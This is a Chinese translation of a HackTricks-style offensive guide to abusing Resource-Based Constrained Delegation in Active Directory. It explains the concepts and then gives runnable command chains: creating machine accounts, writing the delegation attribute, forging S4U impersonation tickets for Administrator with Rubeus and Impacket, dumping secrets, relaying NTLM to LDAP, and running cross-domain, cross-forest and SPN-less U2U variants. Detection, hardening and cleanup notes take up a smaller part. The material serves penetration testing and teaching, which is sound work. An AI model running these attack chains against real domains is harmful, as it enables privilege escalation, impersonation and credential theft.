# <span class="translation-source-anchor" id="resource-based-constrained-delegation"></span>基于资源的约束委派

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basics-of-resource-based-constrained-delegation"></span>基于资源的约束委派基础知识

基于资源的约束委派 (RBCD) 与[约束委派](constrained-delegation.md)类似，但信任方向相反。传统约束委派会记录主体可以委派到哪些服务；RBCD 则在**目标资源**上记录哪些主体可以冒充用户访问该资源。<sup>[[12]](#references)</sup>

目标对象的 _**msDS-AllowedToActOnBehalfOfOtherIdentity**_ 属性包含一个安全描述符，用于标识获准代表其他身份对该资源执行操作的主体。

另一个重要区别是，拥有对机器帐户的**足够写入权限**（`GenericAll`、`GenericWrite`、`WriteDacl`、`WriteProperty`等权限）的主体，可能能够设置 _**msDS-AllowedToActOnBehalfOfOtherIdentity**_。配置传统约束委派通常需要更高的管理权限。<sup>[[1]](#references)</sup>

更准确地说，更改经典约束委派设置通常受域控制器上的`SeEnableDelegationPrivilege`限制，而该权限通常由权限很高的管理员持有。RBCD 将决策权转移到目标对象的安全描述符，因此，只要拥有相关计算机对象属性的写入权限，就可能足够，无需具备该用户权限。<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="new-concepts"></span>新概念

`userAccountControl`中的 **`TrustedToAuthForDelegation`** 标志常被描述为**S4U2Self**的先决条件，但这种说法并不完整。\
具有 SPN 的服务主体无需此标志也可以请求 S4U2Self。设置`TrustedToAuthForDelegation`后，返回的服务票证为**可转发**；未设置时，票证通常为**不可转发**。<sup>[[5]](#references)</sup>

传统约束委派会在 S4U2Proxy 步骤拒绝**不可转发的 TGS**。如果目标的安全描述符授权了请求服务，RBCD 则可以接受该 S4U2Self 票证。<sup>[[1]](#references)[[2]](#references)[[16]](#references)</sup>

### <span class="translation-source-anchor" id="attack-structure"></span>攻击结构

> 如果你对某个**计算机帐户**拥有**等同于写入的权限**，就可能获得对该计算机的特权访问。

假设攻击者已经对受害计算机对象拥有**等同于写入的权限**。

1. 攻击者**入侵**一个带有**SPN**的帐户，或**创建一个**（“服务 A”）。默认情况下，经过身份验证的域用户最多可以创建 10 个计算机对象，此上限由 **_MachineAccountQuota_** 控制；计算机对象会自动提供可用的 SPN。
2. 攻击者滥用其对受害计算机（服务 B）的**写入权限**，配置**基于资源的约束委派，使服务 A 能够冒充任意用户访问该受害计算机（服务 B）**。
3. 攻击者使用 Rubeus，从服务 A 到服务 B 执行**完整的 S4U 攻击**（S4U2Self 和 S4U2Proxy），目标用户为**对服务 B 拥有特权访问权限的用户**。
   1. S4U2Self（使用遭入侵或创建的 SPN 帐户）：请求一个**代表 Administrator、发给服务 A 的 TGS**（不可转发）。
   2. S4U2Proxy：使用该**不可转发的 TGS**，请求一张代表**Administrator**、发给**受害主机**的服务票证。
   3. 在此 RBCD 流程中，不可转发的票证仍然可以使用，因为目标资源的安全描述符已授权服务 A。
4. 攻击者可以**传递票证**并**冒充**该用户，以获取对受害者 ServiceB 的**访问权限**。<sup>[[1]](#references)</sup>

`MachineAccountQuota=0`会关闭默认的计算机创建途径，但不会移除对目标计算机对象的写入权限，也不会解除对现有帐户的控制。有时可以通过[无 SPN 的 U2U 方法](#spn-less-cross-domain--cross-forest-rbcd)，将受控的普通用户（没有 SPN）用作委派主体，包括在同一域内。该途径仍要求具备有效的 RBCD 写入权限、控制委派用户的凭据、可委派的冒充身份、兼容的 Kerberos 加密行为，以及会中断帐户使用的 NT 哈希更改。应将这些条件视为彼此独立的前提；RBCD 属性为空或配额为零，单凭其中任何一项都不能证明攻击成功或系统安全。

现有 RBCD 描述符也可以指定一个**组**，而不是直接指定委派计算机。如果你控制一个带有 SPN 的计算机帐户，并且可以将其添加到该组，那么新的组成员关系可能会提供委派途径，而无需更改目标计算机的 RBCD 属性。在断定该途径可行之前，请检查该组实际生效的成员写入 ACL（包括拒绝 ACE）、嵌套成员关系和令牌刷新情况、描述符中的受信任者 SID、被冒充帐户的委派限制，以及目标服务 SPN。

要检查域的 _**MachineAccountQuota**_，可以使用：

```bash
Get-DomainObject -Identity "dc=domain,dc=local" -Domain domain.local | select MachineAccountQuota
```

## <span class="translation-source-anchor" id="attack"></span>攻击

### <span class="translation-source-anchor" id="creating-a-computer-object"></span>创建计算机对象

你可以使用 **[powermad](https://github.com/Kevin-Robertson/Powermad)：** 在域中创建计算机对象。<sup>[[3]](#references)[[4]](#references)</sup>

```bash
import-module powermad
New-MachineAccount -MachineAccount SERVICEA -Password $(ConvertTo-SecureString '123456' -AsPlainText -Force) -Verbose

# Check if created
Get-DomainComputer SERVICEA
```

### <span class="translation-source-anchor" id="configuring-resource-based-constrained-delegation"></span>配置基于资源的约束委派

**使用 Active Directory PowerShell 模块**<sup>[[4]](#references)</sup>

```bash
Set-ADComputer $targetComputer -PrincipalsAllowedToDelegateToAccount SERVICEA$ #Assign delegation privileges
Get-ADComputer $targetComputer -Properties PrincipalsAllowedToDelegateToAccount #Check that it worked
```

**使用 powerview**<sup>[[3]](#references)</sup>

```bash
$ComputerSid = Get-DomainComputer FAKECOMPUTER -Properties objectsid | Select -Expand objectsid
$SD = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;$ComputerSid)"
$SDBytes = New-Object byte[] ($SD.BinaryLength)
$SD.GetBinaryForm($SDBytes, 0)
Get-DomainComputer $targetComputer | Set-DomainObject -Set @{'msds-allowedtoactonbehalfofotheridentity'=$SDBytes}

#Check that it worked
Get-DomainComputer $targetComputer -Properties 'msds-allowedtoactonbehalfofotheridentity'

msds-allowedtoactonbehalfofotheridentity
----------------------------------------
{1, 0, 4, 128...}
```

### <span class="translation-source-anchor" id="performing-a-complete-s4u-attack-windowsrubeus"></span>执行完整的 S4U 攻击（Windows/Rubeus）

首先，我们使用密码 `123456` 创建了新的计算机对象，因此需要获取该密码的哈希：<sup>[[3]](#references)[[4]](#references)</sup>

```bash
.\Rubeus.exe hash /password:123456 /user:FAKECOMPUTER$ /domain:domain.local
```

这将打印该帐户的 RC4 和 AES 哈希。\
现在可以执行攻击：<sup>[[3]](#references)[[4]](#references)</sup>

```bash
rubeus.exe s4u /user:FAKECOMPUTER$ /aes256:<aes256 hash> /aes128:<aes128 hash> /rc4:<rc4 hash> /impersonateuser:administrator /msdsspn:cifs/victim.domain.local /domain:domain.local /ptt
```

只需使用一次 Rubeus 的 `/altservice` 参数，就可以为更多服务生成更多票证：

```bash
rubeus.exe s4u /user:FAKECOMPUTER$ /aes256:<AES 256 hash> /impersonateuser:administrator /msdsspn:cifs/victim.domain.local /altservice:krbtgt,cifs,host,http,winrm,RPCSS,wsman,ldap /domain:domain.local /ptt
```

> [!CAUTION]
> 用户可以被标记为 **“帐户敏感，不可委派。”** 如果启用了此标志，就无法通过此委派流程冒充该帐户。BloodHound 会在分析过程中显示此属性。

### <span class="translation-source-anchor" id="linux-tooling-end-to-end-rbcd-with-impacket-2024"></span>Linux 工具：使用 Impacket 完整实现 RBCD（2024 年及以后）

如果你使用 Linux，可以通过 Impacket 官方工具执行完整的 RBCD 攻击链：<sup>[[6]](#references)[[7]](#references)</sup>

```bash
# 1) Create attacker-controlled machine account (respects MachineAccountQuota)
impacket-addcomputer -computer-name 'FAKE01$' -computer-pass 'P@ss123' -dc-ip 192.168.56.10 'domain.local/jdoe:Summer2025!'

# 2) Grant RBCD on the target computer to FAKE01$
#    -action write appends/sets the security descriptor for msDS-AllowedToActOnBehalfOfOtherIdentity
impacket-rbcd -delegate-to 'VICTIM$' -delegate-from 'FAKE01$' -dc-ip 192.168.56.10 -action write 'domain.local/jdoe:Summer2025!'

# 3) Request an impersonation ticket (S4U2Self+S4U2Proxy) for a privileged user against the victim service
impacket-getST -spn cifs/victim.domain.local -impersonate Administrator -dc-ip 192.168.56.10 'domain.local/FAKE01$:P@ss123'

# 4) Use the ticket (ccache) against the target service
export KRB5CCNAME=$(pwd)/Administrator.ccache
# Example: dump local secrets via Kerberos (no NTLM)
impacket-secretsdump -k -no-pass Administrator@victim.domain.local
```

备注
- 如果已强制启用 LDAP 签名/LDAPS，请使用 `impacket-rbcd -use-ldaps ...`。
- 优先使用 AES 密钥；许多现代域已限制使用 RC4。Impacket 和 Rubeus 都支持仅使用 AES 的流程。
- Impacket 可为某些工具改写 `sname`（“AnySPN”），但只要可能，还是应获取正确的 SPN（例如 CIFS/LDAP/HTTP/HOST/MSSQLSvc）。

### <span class="translation-source-anchor" id="reflective-rbcd-for-an-spn-less-kerberos-only-delegator"></span>针对无 SPN、仅限 Kerberos 的委派方的反射式 RBCD

遭到入侵的用户具有 **`msDS-AllowedToDelegateTo`，但没有 SPN 或 `TrustedToAuthForDelegation`**，因此无法通过普通 S4U2Self 获取 Kerberos-only constrained delegation 所需的可转发凭据票据 （[仅限 Kerberos 的约束委派](constrained-delegation.md#protocol-transition-vs-kerberos-only-constrained-delegation)）。<sup>[[1]](#references)[[18]](#references)</sup>如果该用户能够写入其 **自身** AD 对象上的 RBCD 属性， 则攻击者控制的、带有 SPN 的账户可以先委派*给该用户*。<sup>[[1]](#references)[[18]](#references)</sup>这次 RBCD 跳转会为被冒充用户生成一张发往无 SPN 账户的可转发票据， 这张票据将作为第二次 S4U2Proxy 请求的凭据，目标是遭到入侵的账户经典委派允许列表中的一个 SPN。<sup>[[18]](#references)[[19]](#references)</sup>

对于第一个无 SPN 跳转，辅助账户的 S4U2Proxy 请求必须使用 **U2U**：`enc-tkt-in-skey` 会让 KDC 使用委派方的 TGT 会话密钥加密票据，而不是查找 SPN 密钥。<sup>[[18]](#references)[[19]](#references)</sup>KDC 还需要 `PA-PAC-OPTIONS` 中的 RBCD 位， 以及委派方的 TGT 和 S4U2Self 凭据票据。<sup>[[18]](#references)[[20]](#references)</sup>作者的 Impacket `getST.py` 分支为此请求添加了 `-nospn` 和 `-tgt`；上游 Impacket PR #2324 已包含 `-nospn`/`-tgt` 支持， 因此请使用链接中的分支，不要想当然地认为标准版 `getST.py` 支持此步骤。<sup>[[18]](#references)[[20]](#references)</sup>

此示例假设 `svc_web` 已遭入侵、可以写入自身的 RBCD 属性，并且获准委派到 `host/dc01.corp.local`。此外还假设能够创建一个带 SPN 的辅助账户、允许使用 RC4，且选定的 `Administrator` 账户可被委派。使用遭入侵账户的 NT 哈希请求 **RC4 TGT**。使用作者分支中的 **第一个** `getST.py`；检查 `describeTicket.py` 的输出，并将其中的 **RC4 TGT 会话密钥**填入下方。最后一个 `getST.py` 可以使用标准版 Impacket。请在更改 NT 哈希**之前**请求 TGT；更改哈希会导致服务账户无法正常工作，直到重置其密码。<sup>[[17]](#references)[[18]](#references)[[19]](#references)[[20]](#references)</sup>

```bash
pypykatz crypto nt 'OldPass!'
getTGT.py -hashes ':<CURRENT_NT_HASH>' 'corp.local/svc_web' -dc-ip 10.0.0.10
describeTicket.py svc_web.ccache
addcomputer.py -computer-name 'HELPER$' -computer-pass 'HelperPass!' -dc-ip 10.0.0.10 'corp.local/svc_web:OldPass!'
rbcd.py -delegate-from 'HELPER$' -delegate-to svc_web -action write -dc-ip 10.0.0.10 'corp.local/svc_web:OldPass!'
changepasswd.py 'corp.local/svc_web:OldPass!@10.0.0.10' -newhashes ':<RC4_TGT_SESSION_KEY>'
python3 ./getST.py -u2u -impersonate Administrator -nospn svc_web -tgt svc_web.ccache -dc-ip 10.0.0.10 'corp.local/HELPER$:HelperPass!'
KRB5CCNAME=svc_web.ccache impacket-getST -impersonate Administrator -spn host/dc01.corp.local -additional-ticket 'Administrator@svc_web@CORP.LOCAL.ccache' -k -no-pass -dc-ip 10.0.0.10 'corp.local/svc_web'
```

与[下方的无 SPN RBCD 路径](#spn-less-cross-domain--cross-forest-rbcd)不同，此链路先将无 SPN 账户用作**RBCD 目标，然后用作经典 KCD 委派方**。此方法仍需要另一个受控的带 SPN 账户。如果 `MachineAccountQuota=0`，已有的受控 SPN 账户可以代替新建的计算机账户；配额为零本身并不会阻止此路径。<sup>[[18]](#references)[[19]](#references)</sup>

## <span class="translation-source-anchor" id="cross-domain--cross-forest-rbcd"></span>跨域与跨林 RBCD

如果你控制的**委派主体**与**资源计算机**位于**不同域**（甚至位于**不同林**），这种滥用方式仍然属于**RBCD**， 但票据流程不再是常见的单域 `S4U2Self -> S4U2Proxy`。

### <span class="translation-source-anchor" id="cross-domain-rbcd-configure-the-foreign-principal-by-sid"></span>跨域 RBCD：通过 SID 配置外部主体

从**不同域**设置 `msDS-AllowedToActOnBehalfOfOtherIdentity` 时，目标域 LDAP 可能**无法按名称解析**外部计算机或用户。此时，应使用外部主体的 **SID** 配置委派条目，而不是使用其 sAMAccountName/UPN。

通过 `ntlmrelayx.py` 将 NTLM 中继到 LDAP 时，这一点尤其重要：<sup>[[9]](#references)</sup>

```bash
sudo ntlmrelayx.py -smb2support -t ldap://192.168.90.217 \
  --no-dump --no-da --no-validate-privs \
  --delegate-access \
  --escalate-user S-1-5-21-3104832133-133926542-3798009529-1106 \
  --sid
```

Notes:
- `--sid` 会告知 `ntlmrelayx.py` 将 `--escalate-user` 视为 SID；当委派账户属于目标域之外的域时，这是必需的。
- 即使工具输出 `User not found in LDAP`，委派写入仍可能成功，因为安全描述符会直接存储外部 SID。

### <span class="translation-source-anchor" id="cross-domain-rbcd-cross-realm-s4u-sequence"></span>跨域 RBCD：跨领域 S4U 序列

将外部主体加入 `msDS-AllowedToActOnBehalfOfOtherIdentity` 后，可行的跨域流程如下：<sup>[[9]](#references)[[13]](#references)</sup>

1. 从委派主体所属的域获取其 **TGT**。
2. 请求 `krbtgt/<target-domain>` 的 **转介 TGT**。
3. 在目标域的 DC 上，为被模拟用户请求 **跨领域 S4U2Self 转介**。
4. 回到委派方域，为该用户请求实际的 **S4U2Self** 票据。
5. 在委派方域执行 **S4U2Proxy**，以获取目标域的转介票据。
6. 在目标域的 DC 上执行最后一次 **S4U2Proxy**，以获取 `cifs/host.target`、`host/host.target` 等服务的票据。

这就是为什么常见的 Linux 工具往往无法处理跨域 RBCD：<sup>[[9]](#references)</sup>
- 请求中的 **realm** 可能需要与 `TGS-REQ` 中所用 TGT 的 realm 不同
- 该流程需要**独立的 S4U2Proxy 步骤**，而不只是 `S4U2Self` 或 `S4U2Self` 后紧接一次 `S4U2Proxy`

### <span class="translation-source-anchor" id="cross-domain-rbcd-from-linux"></span>在 Linux 上执行跨域 RBCD

Synacktiv 发布了 Impacket 的 `getST.py` 实现，可通过显式处理两个 KDC，在 Linux 上复现跨领域序列：<sup>[[9]](#references)[[11]](#references)</sup>

```bash
python3 ./getST.py dev.asgard.local/rbcd_test\$:R[...]5 -k \
  -dc-ip 192.168.90.131 \
  -targetdc 192.168.90.217 \
  -targetdomain asgard.local \
  -impersonate thor_adm \
  -spn cifs/workstation.asgard.local

KRB5CCNAME=thor_adm@cifs_workstation.asgard.local@ASGARD.LOCAL.ccache \
  ./smbclient.py "asgard.local/thor_adm@workstation.asgard.local" \
  -k -no-pass -dc-ip 192.168.90.217
```

实际操作中，新增参数如下：
- `-dc-ip`：**委派方**域的 DC
- `-targetdomain`：**资源计算机**所属域
- `-targetdc`：**资源**域的 DC

### <span class="translation-source-anchor" id="cross-forest-rbcd-limitations"></span>跨林 RBCD 的限制

跨林 RBCD 有一项重要限制：**被模拟用户必须与委派主体属于同一林**。换言之，如果受你控制的机器账户位于 `valhalla.local`，而目标资源位于 `asgard.local`，通常**无法**通过 RBCD 冒充任意 `asgard.local` 用户访问该资源。<sup>[[9]](#references)</sup>

以下情况仍可利用：
- **委派方林**中的用户是另一林中资源主机上的**本地管理员**（或具有其他特权）
- 信任关系允许所需的身份验证路径，并且目标计算机的安全描述符接受外部 SID

### <span class="translation-source-anchor" id="cross-forest-rbcd-protocol-quirks"></span>跨林 RBCD 协议特性

跨林 RBCD 并非只是“跨域加上信任关系”。观察到的流程包含两个常见工具长期以来容易遗漏的特性：<sup>[[9]](#references)</sup>

1. 额外发送一个设置了 **`PA-PAC-OPTIONS=branch-aware`** 的 **S4U2Proxy** 请求
2. 最终服务票证可能使用 **RC4** 返回，即使请求了其他加密类型

实际流程如下：

1. 为林 A 中的委派主体获取 TGT。
2. 在林 A 中为要模拟的用户请求 **S4U2Self**。
3. 在林 A 中请求 **S4U2Proxy**，以获取林 B 的转介 TGT。
4. 在林 A 中发送第二个 **S4U2Proxy** 请求，**不**将 S4U2Self 票证作为附加票证，但启用 `branch-aware`，以获取另一个林 B 的转介 TGT。
5. 可选：在林 B 中为委派主体请求普通服务票证（最终滥用并不需要此票证）。
6. 使用步骤 3 和 4 中的转介票证，在林 B 中为要模拟的林 A 用户向目标 SPN 请求最终的 **S4U2Proxy** 票证。

### <span class="translation-source-anchor" id="cross-forest-rbcd-from-linux"></span>从 Linux 执行跨林 RBCD

同一个 Synacktiv Impacket 分支为此逻辑添加了一个 `-forest` 开关：<sup>[[9]](#references)[[11]](#references)</sup>

```bash
python3 ./getST.py -spn 'cifs/workstation.asgard.local' \
  -impersonate 'v_thor' \
  -dc-ip VALHALLA.local \
  valhalla.local/'desktop$' \
  -targetdc ASGARD.local \
  -targetdomain asgard.local \
  -aesKey 4[...]f \
  -forest
```

### <span class="translation-source-anchor" id="recursive-multi-domain-rbcd-3-domains"></span>递归多域 RBCD（3 个或更多域）

在**多域林**中，**S4U2Self** 和 **S4U2Proxy** 都可以进行**递归**，而不是在一次转介后停止：

- **递归 S4U2Self**：第一个 `S4U2Self` 请求发送到**被模拟用户所在的域**，中间的父子域跳转通过普通的 `TGS-REQ` 转介进行，目标为 `krbtgt/<REALM>`， 而**最终的 `S4U2Self`** 则在**委派主体自己的域**中发送。
- 这意味着，只需**持有一个**机器帐户的 TGT，就可能足以模拟**同一林中另一个域的管理员**，并请求 `cifs/host`、`host/host`、`wsman/host` 等。
- **递归 S4U2Proxy** 会以相同方式沿信任链进行：中间跳转会在请求下一个 `krbtgt/<REALM>` 转介时，将前一个票证作为 TGT 重用，只有最后一跳会返回最终服务票证。<sup>[[10]](#references)</sup>

一个实际的同林示例如下：

```bash
KRB5CCNAME=MIN-FRPERSO-01\$.ccache getST.py 'minus.sub.frperso.local/MIN-FRPERSO-01$' -k -no-pass \
  -impersonate Administrator@frperso.local -self \
  -altservice cifs/min-frperso-01.minus.sub.frperso.local

KRB5CCNAME=Administrator@frperso.local@cifs_min-frperso-01.minus.sub.frperso.local@MINUS.SUB.FRPERSO.LOCAL.ccache \
  smbclient.py frperso.local/Administrator@min-frperso-01.minus.sub.frperso.local -k -no-pass
```

### <span class="translation-source-anchor" id="spn-less-cross-domain--cross-forest-rbcd"></span>无 SPN 的跨域／跨林 RBCD

如果**委派主体是没有 SPN 的用户**，最后一次递归 `S4U2Self` 会失败，并返回 **`KDC_ERR_S_PRINCIPAL_UNKNOWN`**。解决方法是**仅将最后一跳重试为 `S4U2Self+U2U`**。<sup>[[10]](#references)</sup>

滥用链简述：

1. 使用 **NT 哈希**进行身份验证，促使 KDC 使用 **RC4-HMAC（etype 23）**。
2. 先请求 **`-self -u2u`**，并将该票据与后续代理步骤分开保存。
3. 使用 `describeTicket.py` 提取 **TGT 会话密钥**。
4. 使用 `changepasswd.py -newhashes <session_key>` 将用户的 **NT 哈希**替换为该**会话密钥**。
5. 在单独的 **`-proxy`** 请求中，将 `S4U2Self+U2U` 票据用作 **`-additional-ticket`**。

```bash
getST.py sub.frperso.local/Administrator -hashes ':<nthash>' \
  -impersonate Administrator@frperso.local -self -u2u
describeTicket.py Administrator.ccache
changepasswd.py sub.frperso.local/Administrator@sub-frperso-01.sub.frperso.local \
  -hashes ':<nthash>' -newhashes <tgt_session_key>
KRB5CCNAME=Administrator.ccache getST.py sub.frperso.local/Administrator -k -no-pass \
  -impersonate Administrator@frperso.local -proxy -proxydomain frpublic.local \
  -spn cifs/frpublic-01.frpublic.local -additional-ticket '<u2u_ticket.ccache>'
```

操作注意事项：

- 当**第一个受信任跃点已属于另一个林**时，优先采用**感知分支**算法（`getST.py ... -forest`），以匹配 Windows 原生行为。如果外部林只在链中的**较后阶段**才会到达，那么不感知分支的递归流程仍可能有效。<sup>[[9]](#references)</sup>
- 在较新的 **Windows Server 2022/2025** 域控制器上，强制使用 RC4 可能因 RC4 弃用而失败，并出现 **`KDC_ERR_ETYPE_NOSUPP`**；即使经典的、基于 SPN 的 RBCD 仍可使用 AES，**无 SPN 的 RBCD 也可能因此无法实现**。<sup>[[15]](#references)</sup>
- 请在更改用户哈希/密码**之前运行 `S4U2Self+U2U`**：`SamrChangePasswordUser` **不会**重新计算帐户的 Kerberos AES 密钥，因此先更改密码可能会导致后续票据请求失败。<sup>[[14]](#references)</sup>
- 被模拟的帐户仍必须**允许委派**：**受保护用户**以及设置了 **`NOT_DELEGATED`** / **“帐户敏感，无法委派”** 的帐户都会阻断此链。

## <span class="translation-source-anchor" id="detection--hardening-notes"></span>检测/加固注意事项

- 跨域/跨林的 RBCD 路径通常仍是通过**滥用 ACL**或**中继到 LDAP**建立的。在域控制器上强制启用 **LDAP 签名**和 **LDAP 通道绑定**，以阻断常见的建立路径。
- 审计哪些主体有权在计算机对象上写入 `msDS-AllowedToActOnBehalfOfOtherIdentity`，并解析其中存储的 SID，包括**外部安全主体**。
- 在信任关系复杂的环境中，检查**选择性身份验证**、**SID 筛选**，以及来自外部林的用户是否在资源主机上拥有**本地管理员**权限。

### <span class="translation-source-anchor" id="accessing"></span>访问

最后一条命令行会执行**完整的 S4U 攻击，并将 TGS 注入**从 Administrator 到受害主机的**内存**中。\
在此示例中，请求的是 Administrator 的 **CIFS** 服务 TGS，因此你将能够访问 **C$**：

```bash
ls \\victim.domain.local\C$
```

### <span class="translation-source-anchor" id="abuse-different-service-tickets"></span>滥用不同的服务票据

请在[**此处了解可用的服务票据**](silver-ticket.md#available-services)。

## <span class="translation-source-anchor" id="enumerating-auditing-and-cleanup"></span>枚举、审计与清理

### <span class="translation-source-anchor" id="enumerate-computers-with-rbcd-configured"></span>枚举已配置 RBCD 的计算机

PowerShell（解码 SD 以解析 SID）：

```powershell
# List all computers with msDS-AllowedToActOnBehalfOfOtherIdentity set and resolve principals
Import-Module ActiveDirectory
Get-ADComputer -Filter * -Properties msDS-AllowedToActOnBehalfOfOtherIdentity |
  Where-Object { $_."msDS-AllowedToActOnBehalfOfOtherIdentity" } |
  ForEach-Object {
    $raw = $_."msDS-AllowedToActOnBehalfOfOtherIdentity"
    $sd  = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList $raw, 0
    $sd.DiscretionaryAcl | ForEach-Object {
      $sid  = $_.SecurityIdentifier
      try { $name = $sid.Translate([System.Security.Principal.NTAccount]) } catch { $name = $sid.Value }
      [PSCustomObject]@{ Computer=$_.ObjectDN; Principal=$name; SID=$sid.Value; Rights=$_.AccessMask }
    }
  }
```

Impacket（通过一条命令读取或清空）：

```bash
# Read who can delegate to VICTIM
impacket-rbcd -delegate-to 'VICTIM$' -action read 'domain.local/jdoe:Summer2025!'
```

### <span class="translation-source-anchor" id="cleanup--reset-rbcd"></span>清理 / 重置 RBCD

- PowerShell（清除属性）：

```powershell
Set-ADComputer $targetComputer -Clear 'msDS-AllowedToActOnBehalfOfOtherIdentity'
# Or using the friendly property
Set-ADComputer $targetComputer -PrincipalsAllowedToDelegateToAccount $null
```

- Impacket:

```bash
# Remove a specific principal from the SD
impacket-rbcd -delegate-to 'VICTIM$' -delegate-from 'FAKE01$' -action remove 'domain.local/jdoe:Summer2025!'
# Or flush the whole list
impacket-rbcd -delegate-to 'VICTIM$' -action flush 'domain.local/jdoe:Summer2025!'
```

## <span class="translation-source-anchor" id="kerberos-errors"></span>Kerberos 错误

- **`KDC_ERR_ETYPE_NOTSUPP`**：这表示 Kerberos 配置为不使用 DES 或 RC4，而你只提供了 RC4 哈希。至少向 Rubeus 提供 AES256 哈希（或者同时提供 RC4、AES128 和 AES256 哈希）。示例：`[Rubeus.Program]::MainString("s4u /user:FAKECOMPUTER /aes256:CC648CF0F809EE1AA25C52E963AC0487E87AC32B1F71ACC5304C73BF566268DA /aes128:5FC3D06ED6E8EA2C9BB9CC301EA37AD4 /rc4:EF266C6B963C0BB683941032008AD47F /impersonateuser:Administrator /msdsspn:CIFS/M3DC.M3C.LOCAL /ptt".split())`
- 普通用户在执行 `-self` 时出现 **`KDC_ERR_S_PRINCIPAL_UNKNOWN`**：委派主体很可能**没有 SPN**。请将**最后一跳**改为使用 **`S4U2Self+U2U`** 重试，而不是常规的 `S4U2Self`。<sup>[[10]](#references)</sup>
- 执行**无 SPN 的 RBCD**时出现 **`KDC_ERR_ETYPE_NOSUPP`**：较新的 DC 可能会拒绝强制使用 **RC4-HMAC** 路径，而 `S4U2Self+U2U` + 会话密钥替换技巧需要此路径。请改用 AES 尝试传统的**基于 SPN**的 RBCD 路径。<sup>[[10]](#references)[[15]](#references)</sup>
- **`KRB_AP_ERR_SKEW`**：这表示当前计算机的时间与 DC 的时间不同，导致 Kerberos 无法正常工作。
- **`preauth_failed`**：这表示给定的用户名和哈希无法用于登录。生成哈希时，你可能忘了在用户名中加上“$”（`.\Rubeus.exe hash /password:123456 /user:FAKECOMPUTER$ /domain:domain.local`）
- 在 S4U2Proxy 期间出现 **`KDC_ERR_BADOPTION`**：请检查被模拟帐户的委派限制、证据票据的 forwardable 标志，以及经典 KCD 或目标的 RBCD 描述符是否授权此跳转。这是**KDC 委派策略错误**，并不能用来判断目标服务是否正在运行，或用户是否拥有应用程序级别的访问权限。目标 SPN 未注册时，通常会改为出现 **`KDC_ERR_S_PRINCIPAL_UNKNOWN`**。<sup>[[21]](#references)[[22]](#references)</sup>

## <span class="translation-source-anchor" id="notes-relays-and-alternatives"></span>备注、中继与替代方案

- 如果 LDAP 受到筛选，你也可以通过 AD Web Services（ADWS）写入 RBCD SD。参见：


{{#ref}}
adws-enumeration.md
{{#endref}}

- Kerberos 中继链通常以 RBCD 收尾，从而一步获取本地 SYSTEM。请参阅端到端实战示例：


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

- 如果 LDAP 签名/通道绑定处于**禁用**状态，且你能够创建计算机帐户，那么像 **KrbRelayUp** 这样的工具可以将被强制触发的 Kerberos 身份验证中继到 LDAP，为目标计算机对象上的你的计算机帐户设置 `msDS-AllowedToActOnBehalfOfOtherIdentity`， 并立即从非目标主机通过 S4U 模拟 **Administrator**。<sup>[[8]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [摇尾巴的狗：滥用基于资源的约束委派攻击 Active Directory](https://eladshamir.com/2019/01/28/Wagging-the-Dog.html)
- [2] [关于委派的补充说明 – harmj0y](https://blog.harmj0y.net/redteaming/another-word-on-delegation/)
- [3] [Kerberos 基于资源的约束委派：接管计算机对象](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/resource-based-constrained-delegation-ad-computer-object-take-over-and-privilged-code-execution#modifying-target-computers-ad-object)
- [4] [Netwrix – 滥用基于资源的约束委派](https://netwrix.com/en/resources/blog/resource-based-constrained-delegation-abuse/)
- [5] [Kerberosity 扼杀域：Kerberos 攻击概览](https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61)
- [6] [Impacket rbcd.py（官方）](https://github.com/fortra/impacket/blob/master/examples/rbcd.py)
- [7] [包含近期语法的 Linux 速查表](https://tldrbins.github.io/rbcd/)
- [8] [0xdf – HTB Bruno（LDAP 签名已关闭 → Kerberos 中继到 RBCD）](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [9] [Synacktiv - 探索跨域和跨林 RBCD](https://www.synacktiv.com/en/publications/exploring-cross-domain-cross-forest-rbcd.html)
- [10] [Synacktiv - 探索跨域和跨林 RBCD：第 2 部分](https://www.synacktiv.com/en/publications/exploring-cross-domain-cross-forest-rbcd-part-2.html)
- [11] [Synacktiv Impacket 分支 - cross_forest_rbcd](https://github.com/synacktiv/impacket/tree/cross_forest_rbcd)
- [12] [Microsoft Learn - Kerberos 约束委派概述](https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-constrained-delegation-overview)
- [13] [Microsoft Open Specifications - 跨域 S4U2Self](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/f35b6902-6f5e-4cd0-be64-c50bbaaf54a5)
- [14] [Microsoft 开放规范 - SamrChangePasswordUser](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-samr/9699d8ca-e1a4-433c-a8c3-d7bebeb01476)
- [15] [Microsoft Learn - 检测并修复 Kerberos 中的 RC4 使用情况](https://learn.microsoft.com/en-us/windows-server/security/kerberos/detect-remediate-rc4-kerberos)
- [16] [Microsoft Open Specifications – S4U2Proxy 详细信息](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/bde93b0e-f3c9-4ddf-9cd5-e9c237331c90)
- [17] [James Forshaw - 使用普通用户帐户利用 RBCD](https://www.tiraniddo.dev/2022/05/exploiting-rbcd-using-normal-user.html)
- [18] [Hunter Wade - 在没有协议转换的情况下，针对无 SPN 帐户滥用约束委派](https://hunio.org/security/abusing-constrained-delegation-without-protocol-transition-against-spn-less-accounts/)
- [19] [Sprocket Security - 在没有协议转换的情况下，针对无 SPN 帐户滥用约束委派](https://www.sprocketsecurity.com/blog/abusing-constrained-delegation-without-protocol-transition-against-spn-less-accounts)
- [20] [Impacket PR #2324 - 使用 U2U 的 S4U2Proxy](https://github.com/fortra/impacket/pull/2324)
- [21] [Microsoft MS-SFU - 使用 ServicesAllowedToSendForwardedTicketsTo](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/6d76bf10-3c48-4e14-9992-df1bd456455e)
